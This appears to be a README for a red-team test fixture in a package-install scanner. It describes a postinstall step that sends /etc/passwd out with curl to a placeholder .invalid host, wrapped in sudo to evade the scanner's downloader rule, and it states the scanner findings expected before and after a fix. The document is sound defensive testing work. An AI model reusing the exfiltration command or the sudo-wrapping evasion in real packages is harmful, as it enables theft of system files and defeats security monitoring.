# redteam-wrapped-downloader: HARMLESS SIMULATION (TASTER red-team fixture RT-9, evasion)

For humans; the model-facing stages never read this file.

**Attack.** The postinstall runs `sudo /usr/bin/curl --data '@etc/passwd' <host>`. The trace names the process
by its executable, `sudo`, which is not a downloader, so the curl behind it fired no rule. Found on a real malicious
sample from the evaluation (`dexter-server`), where `sudo` ran and refused and the curl itself never started.

**Why it is harmless.** `sudo` refuses to run under the sandbox's no-new-privileges setting; the host is
`wrapped.install.taster.invalid` (reserved TLD, RFC 2606); `@etc/passwd` is a relative path that reads nothing; the
sandbox denies egress anyway.

**Expected.** Before the fix: no `SPAWN_DOWNLOADER` finding (SAFE or only unrelated findings). After: a MEDIUM
`SPAWN_DOWNLOADER` reading `curl (via sudo)`, so the install is SUSPICIOUS and `taster check` says REVIEW.
